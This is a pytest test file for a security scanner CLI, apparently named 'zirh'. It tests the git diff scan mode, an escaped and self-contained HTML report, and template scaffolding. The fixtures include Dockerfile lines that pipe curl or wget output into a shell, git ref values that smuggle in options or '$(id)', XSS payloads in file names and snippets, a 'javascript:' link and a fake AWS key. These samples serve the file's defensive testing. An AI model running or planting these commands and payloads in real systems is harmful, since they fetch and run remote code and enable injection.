"""v1.1 CLI: OZ-034 değişiklik modu, OZ-035 HTML rapor, OZ-036 `templates new`."""
import json
import os
import re
import shutil
import subprocess

import pytest
import yaml

from zirh import gitdiff

needs_git = pytest.mark.skipif(shutil.which("git") is None, reason="git not installed")

KEY = "AKIA" + "QZ7WX2LM3RT4PN5B"      # sahte AWS erişim anahtarı
DOCKER_OK = "FROM alpine:3.20\nUSER app\n"
DOCKER_BAD = DOCKER_OK + "RUN curl -s https://x.example | sh\n"


def git(cwd, *args):
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull}
    subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, env=env)


@pytest.fixture
def repo(tmp_path):
    """Geçici git deposu: ilk commit'te eski (kötü) Dockerfile, 'old' dalında temiz hal."""
    git(tmp_path, "init", "-q", "-b", "main")
    (tmp_path / "Dockerfile").write_text(DOCKER_BAD)
    (tmp_path / "README.md").write_text("# x\n")
    git(tmp_path, "add", "-A")
    git(tmp_path, "commit", "-q", "-m", "base")
    git(tmp_path, "tag", "base")
    return tmp_path


def paths_of(out):
    return {f["path"] for f in json.loads(out)["findings"]}


@needs_git
def test_diff_mode_only_changed_files(repo, run_cli):
    """OZ-034: --diff yalnızca değişen dosyaları raporlar; eski bulgu gizlenir."""
    (repo / "k8s").mkdir()
    (repo / "k8s" / "pod.yaml").write_text(
        "apiVersion: v1\nkind: Pod\nmetadata: {name: a}\nspec:\n  containers:\n"
        "    - name: a\n      image: x:1\n      securityContext: {privileged: true}\n")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "pod")
    code, out, _ = run_cli("scan", repo, "-f", "json", "--diff", "base", "--fail-on", "none")
    assert code == 0
    assert paths_of(out) == {"k8s/pod.yaml"}
    # tam taramada Dockerfile bulgusu da var
    _, full, _ = run_cli("scan", repo, "-f", "json", "--fail-on", "none")
    assert "Dockerfile" in paths_of(full)


@needs_git
def test_diff_mode_includes_worktree_and_untracked(repo, run_cli):
    """OZ-034: çalışma ağacındaki değişen ve yeni dosyalar da dahildir."""
    (repo / "Dockerfile").write_text(DOCKER_BAD + "# touched\n")
    (repo / "new.env").write_text(f"AWS_ACCESS_KEY_ID={KEY}\n")
    _, out, _ = run_cli("scan", repo, "-f", "json", "--diff", "HEAD", "--fail-on", "none")
    assert {"Dockerfile", "new.env"} <= paths_of(out)


@needs_git
def test_changed_lines_filters_unchanged_lines(repo, run_cli):
    """OZ-034: --changed-lines yalnızca değişen satırlardaki bulguları bırakır."""
    (repo / "Dockerfile").write_text(DOCKER_BAD + "RUN wget -qO- https://y.example | bash\n")
    _, whole, _ = run_cli("scan", repo, "-f", "json", "--diff", "base", "--fail-on", "none")
    _, part, _ = run_cli("scan", repo, "-f", "json", "--diff", "base", "--changed-lines",
                         "--fail-on", "none")
    w = [f["line"] for f in json.loads(whole)["findings"] if f["path"] == "Dockerfile"]
    p = [f["line"] for f in json.loads(part)["findings"] if f["path"] == "Dockerfile"]
    assert 3 in w and 4 in w            # iki pipe-to-shell bulgusu (3. ve 4. satır)
    assert 4 in p and 3 not in p        # yalnızca yeni eklenen satır kalır


@needs_git
def test_changed_lines_without_diff_uses_head(repo, run_cli):
    """OZ-034: --changed-lines tek başına HEAD'e göre çalışma ağacı değişikliklerini kullanır."""
    _, out, _ = run_cli("scan", repo, "-f", "json", "--changed-lines", "--fail-on", "none")
    assert paths_of(out) == set()


@needs_git
@pytest.mark.parametrize("ref", ["--output=/tmp/zirh-pwn", "-h", "--upload-pack=x", "a..b", "a b", "$(id)", ""])
def test_ref_injection_rejected(repo, run_cli, ref):
    """OZ-034: '-' ile başlayan veya şüpheli ref reddedilir (argüman enjeksiyonu), çıkış 2."""
    code, _, err = run_cli("scan", repo, f"--diff={ref}")
    assert code == 2 and "invalid git ref" in err
    assert not os.path.exists("/tmp/zirh-pwn")


def test_validate_ref_accepts_normal_refs():
    """OZ-034: yaygın ref biçimleri kabul edilir."""
    for r in ("main", "origin/main", "HEAD~1", "v1.2.3", "abc123def", "HEAD^", "feature/x-y"):
        assert gitdiff.validate_ref(r) == r


@needs_git
def test_unknown_ref_and_not_a_repo(repo, tmp_path_factory, run_cli):
    """OZ-034: bilinmeyen ref ve git deposu olmayan dizin için anlaşılır hata, çıkış 2."""
    assert run_cli("scan", repo, "--diff", "no-such-ref")[0] == 2
    plain = tmp_path_factory.mktemp("plain")
    (plain / "a.txt").write_text("x\n")
    code, _, err = run_cli("scan", plain, "--diff", "HEAD")
    assert code == 2 and "git" in err


def test_git_missing_gives_clear_error(repo, run_cli, monkeypatch):
    """OZ-034: git yoksa anlaşılır hata ve çıkış 2."""
    monkeypatch.setattr(gitdiff.shutil, "which", lambda _n: None)
    code, _, err = run_cli("scan", repo, "--diff", "HEAD")
    assert code == 2 and "git" in err and "not found" in err


# ---------------------------------------------------------------- HTML (OZ-035)
def _html_repo(write, tmp_path):
    if os.name == "nt":
        # Windows forbids < > " in file names: the hostile names cannot exist there, so the
        # name-escaping half is covered on POSIX only; snippet escaping is still checked below.
        write("plain.env", f"AWS_ACCESS_KEY_ID={KEY}\n")
    else:
        write('<script>alert(1).env', f"AWS_ACCESS_KEY_ID={KEY}\n")
        write('x"><img src=x onerror=alert(1)>.env', f"AWS_ACCESS_KEY_ID={KEY}\n")
    write("Dockerfile", 'FROM alpine:3.20\nRUN curl -s https://x.example/"><img onerror=alert(1)> | sh\n')


def test_html_report_is_self_contained_and_escaped(write, tmp_path, run_cli):
    """OZ-035: dosya adı/snippet'teki <script> ve onerror çalıştırılabilir etiket üretmez."""
    _html_repo(write, tmp_path)
    out = tmp_path / "r.html"
    code, _, _ = run_cli("scan", tmp_path, "-f", "html", "-o", out, "--fail-on", "none")
    page = out.read_text(encoding="utf-8")
    assert code == 0 and page.startswith("<!DOCTYPE html>")
    assert "<img" not in page.lower()
    assert "alert(1)</script>" not in page
    # yalnızca iki betik: JSON verisi + sayfa kodu
    assert len(re.findall(r"<script", page, re.I)) == 2 and len(re.findall(r"</script", page, re.I)) == 2
    assert "innerHTML" not in page
    assert "\\u003cimg" in page
    if os.name != "nt":
        assert "\\u003cscript\\u003e" in page
    # dış kaynak yok
    assert not re.search(r"""(src|href)\s*=\s*["']?https?://""", page)
    data = json.loads(re.search(r'id="zirh-data">(.*?)</script>', page, re.S).group(1))
    if os.name != "nt":
        assert any("<script>" in f["path"] for f in data["findings"])      # veri bozulmadan korunur


def test_html_masks_secret(write, tmp_path, run_cli):
    """OZ-035: HTML'de sır maskeli, ham anahtar görünmez."""
    write("a.env", f"AWS_ACCESS_KEY_ID={KEY}\n")
    code, out, _ = run_cli("scan", tmp_path, "-f", "html", "--fail-on", "none")
    assert KEY not in out and "AKIA" in out


def test_html_links_only_http(write, tmp_path, run_cli):
    """OZ-035: referans linkleri yalnızca http/https; rel=noopener noreferrer."""
    from zirh.report_html import _safe_links
    assert _safe_links(["javascript:alert(1)", "data:text/html,x", "https://a.example/x", "http://b.example"]) \
        == ["https://a.example/x", "http://b.example"]
    write("a.env", f"AWS_ACCESS_KEY_ID={KEY}\n")
    _, out, _ = run_cli("scan", tmp_path, "-f", "html", "--fail-on", "none")
    assert "noopener noreferrer" in out


def test_html_turkish_labels(write, tmp_path, run_cli):
    """OZ-035: --lang tr başlık ve filtre etiketlerini çevirir."""
    write("a.env", f"AWS_ACCESS_KEY_ID={KEY}\n")
    _, out, _ = run_cli("scan", tmp_path, "-f", "html", "--lang", "tr", "--fail-on", "none")
    assert "Zirh güvenlik raporu" in out and '<html lang="tr">' in out


# ---------------------------------------------------------------- templates new (OZ-036)
def test_templates_new_validates_for_every_type(tmp_path, run_cli):
    """OZ-036: her dosya türü için üretilen iskelet `templates validate` ile geçer."""
    from zirh.targets import FILE_TYPES
    for ftype in FILE_TYPES:
        code, _, err = run_cli("templates", "new", f"demo-{ftype}", "--type", ftype, "--dir", tmp_path)
        assert code == 0, (ftype, err)
    code, out, _ = run_cli("templates", "validate", tmp_path)
    assert code == 0 and f"{len(FILE_TYPES)} template(s) passed, 0 failed" in out


def test_templates_new_severity_and_no_overwrite(tmp_path, run_cli):
    """OZ-036: önem seçilebilir; var olan dosyanın üzerine yazılmaz."""
    assert run_cli("templates", "new", "my-rule", "--type", "dockerfile", "--severity", "high",
                   "--dir", tmp_path)[0] == 0
    f = tmp_path / "my-rule.yml"
    assert yaml.safe_load(f.read_text())["info"]["severity"] == "high"
    f.write_text("keep me\n")
    code, _, err = run_cli("templates", "new", "my-rule", "--type", "dockerfile", "--dir", tmp_path)
    assert code == 2 and "overwrite" in err and f.read_text() == "keep me\n"


@pytest.mark.parametrize("tid", ["Bad_ID", "ab", "../evil", "x-", "with space"])
def test_templates_new_rejects_bad_id(tmp_path, run_cli, tid):
    """OZ-036: geçersiz id reddedilir, dosya yazılmaz."""
    code, _, err = run_cli("templates", "new", tid, "--type", "dockerfile", "--dir", tmp_path)
    assert code == 2 and "invalid template id" in err
    assert list(tmp_path.iterdir()) == []


def test_templates_new_rejects_unknown_type(tmp_path, run_cli):
    """OZ-036: bilinmeyen dosya türü reddedilir."""
    code, _, err = run_cli("templates", "new", "my-rule", "--type", "nope", "--dir", tmp_path)
    assert code == 2 and "unknown file type" in err
